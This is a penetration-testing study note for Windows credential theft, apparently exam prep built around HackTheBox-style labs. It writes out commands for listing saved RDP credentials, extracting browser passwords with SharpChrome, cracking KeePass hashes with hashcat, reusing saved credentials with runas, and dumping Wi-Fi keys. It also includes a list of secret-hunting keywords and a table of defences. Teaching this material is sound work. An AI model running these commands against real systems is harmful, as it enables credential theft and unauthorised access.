```markdown
---
tags:
  - cpts
  - penetration-testing
  - "credential-theft"
date: "{{DATE}}"
status: complete
difficulty: intermediate
---

# Further Credential Theft

> **🎯 Objective:** Learn advanced techniques to extract stored credentials from various sources on a Windows system.

---

## 📋 Overview

Advanced credential theft techniques go beyond basic file searches to extract stored credentials from browsers, password managers, registry storage, saved RDP sessions, and wireless profiles. These methods target credentials stored by applications, Windows features, and user convenience configurations.

**Key Concepts:**
- Credential Storage Mechanisms
- Automated Extraction Tools
- Manual Registry Hunting

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p- {{TARGET_IP}}
```

### Service-Specific Enumeration
```bash
enum4linux -a {{TARGET_IP}}
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Cmdkey saved credentials | Unauthorized access to RDP sessions | High |
| Browser credential extraction | Compromise of web application logins | Medium |
| KeePass database cracking | Exposure of sensitive passwords | Critical |
| Email credential mining | Access to internal communications | High |
| LaZagne automated extraction | Comprehensive credential harvesting | Critical |
| SessionGopher remote access tool credentials | Unauthorized access to network devices | High |
| Registry credential storage | Compromise of auto-logon configurations | Medium |

### Misconfiguration Checklist
- [ ] AutoLogon enabled with cleartext passwords in the registry.
- [ ] KeePass databases stored without strong encryption.
- [ ] Browser password managers not protected by master passwords.
- [ ] Saved RDP credentials accessible to unauthorized users.
- [ ] WiFi profiles containing unencrypted network keys.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Cmdkey Saved Credentials
```bash
# List saved credentials for Terminal Services/RDP
cmdkey /list

# Example output:
Target: LegacyGeneric:target=TERMSRV/SQL01
Type: Generic
User: inlanefreight\bob
```

### Attack Vector 2: Browser Credentials
```powershell
# Use SharpChrome to extract saved passwords
.\SharpChrome.exe logins /unprotect

# Example output:
--- Chrome Credential ---
file_path: C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Login Data
signon_realm: https://vc01.inlanefreight.local/
username: bob@inlanefreight.local
password: Welcome1
```

### Attack Vector 3: KeePass Database Cracking
```bash
# Extract hash from .kdbx file
python2.7 keepass2john.py ILFREIGHT_Help_Desk.kdbx

# Crack with Hashcat (mode 13400)
hashcat -m 13400 keepass_hash /opt/useful/seclists/Passwords/Leaked-Databases/rockyou.txt
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Use saved credentials with runas
runas /savecred /user:inlanefreight\bob "COMMAND HERE"

# RDP connections will automatically use saved credentials
```

### Persistence & Lateral Movement
```cmd
# Enumerate and exploit wireless profiles
netsh wlan show profile ilfreight_corp key=clear

# Example output:
Security settings
-----------------
    Authentication         : WPA2-Personal
    Cipher                 : CCMP
    Security key           : Present
    Key Content            : ILFREIGHTWIFI-CORP123908!
```

---

## 🗺️ Exam Mental Model

```text
Credential Theft -> Cmdkey Saved Credentials -> Browser Credentials -> KeePass Database Cracking -> Email Credential Mining -> LaZagne Automated Extraction -> SessionGopher Remote Access Tool Credentials -> Registry Credential Storage -> WiFi Password Extraction
```

> [!SUCCESS] Rule of Thumb for Credential Theft
> Always check multiple storage mechanisms and use automated tools to maximize credential extraction.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Cmdkey saved credentials | Monitor cmdkey /list events | Disable AutoLogon or use encrypted storage |
| Browser credential extraction | Detect browser database access patterns | Implement strong master passwords for password managers |
| KeePass database cracking | Monitor KeePass file access | Regularly audit and update password manager configurations |
| Email credential mining | Analyze Exchange mailbox searches | Limit user permissions to sensitive email data |
| LaZagne automated extraction | Monitor LaZagne process execution | Use least privilege principles for saved credentials |
| SessionGopher remote access tool credentials | Detect PowerShell session enumeration | Segregate admin tools on a separate network segment |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Multiple credential storage mechanisms exist beyond files.
> 2. Browser credentials are easily extractable with tools like SharpChrome.
> 3. Password managers can be cracked if master passwords are weak.
> 4. Registry storage often contains cleartext credentials.
> 5. Automated tools like LaZagne provide comprehensive extraction.
> 6. WiFi passwords can enable lateral network access.

---

## 🔗 Related Topics

- [[credential-management]]
- [[automated-exploitation]]
- [[CPTS-PREP-OFFSec/attacking-enterprise-networks/post-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Further Credential Theft
- [ ] CTF Challenge: Extracting RDP Credentials
- [ ] Reproduce exploit manually without tools
```